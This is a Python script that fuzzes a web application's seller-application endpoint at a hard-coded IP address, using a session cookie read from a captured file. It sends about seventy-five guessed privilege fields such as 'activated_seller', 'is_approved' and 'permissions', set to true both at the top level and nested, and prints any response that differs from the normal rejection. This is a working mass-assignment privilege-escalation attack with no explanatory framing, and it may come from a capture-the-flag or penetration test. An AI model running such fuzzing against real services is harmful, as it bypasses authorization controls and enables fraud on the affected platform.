import json, urllib.request, urllib.error, concurrent.futures as cf
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=[l.strip().split('\t')[-1] for l in open('/tmp/lum3.txt') if 'lsid' in l][0]
H={'Content-Type':'application/json','User-Agent':UA,'Cookie':'lsid='+lsid}
def post(payload):
    r=urllib.request.Request(B+'/api/seller/apply', data=json.dumps(payload).encode(), headers=H)
    try:
        with urllib.request.urlopen(r,timeout=25) as resp: return resp.read().decode()
    except urllib.error.HTTPError as e: return 'HTTP%d %s'%(e.code,e.read().decode()[:200])
    except Exception as e: return 'ERR '+str(e)
names=['activated_seller','is_activated_seller','seller_activated','seller_status','seller_approved','approved_seller','verified_seller','seller_verified','seller_bond','bond_status','onboarded','onboarding','is_active','active_seller','is_seller_activated','seller_activation','activation','seller_onboarded','seller_plan','seller_tier','seller_type','store_approved','store_status','application_status','application','application_approved','is_approved','is_verified','isVerified','sellerApproved','activatedSeller','account_status','account_state','state','kyc','kyc_status','documents','document','payout','payouts','tax_id','gst','business','company','owner','user_id','account_id','seller_id','store_id','storeId','merchant','merchant_id','can_sell','canSell','sell','selling','enabled','disabled','flags','features','permissions','perms','grant','role_name','user_role','account_role','userType','kind','class','category','level','access_level','clearance','authorized','authorised','authorization']
def top(name):
    p={"store":"SpiceRoute","profile":{"description":"x"},name:True}
    return ('top',name,post(p))
def nest(name):
    p={"store":"SpiceRoute","profile":{"description":"x",name:True}}
    return ('nest',name,post(p))
jobs=[]
with cf.ThreadPoolExecutor(max_workers=12) as ex:
    for n in names:
        jobs.append(ex.submit(top,n)); jobs.append(ex.submit(nest,n))
    for j in jobs:
        try: kind,name,resp=j.result()
        except Exception as e: print('EXC',e); continue
        if 'application received; account is not yet an activated seller' not in resp:
            print('DIFF',kind,name,'->',resp[:200], flush=True)
print('done')
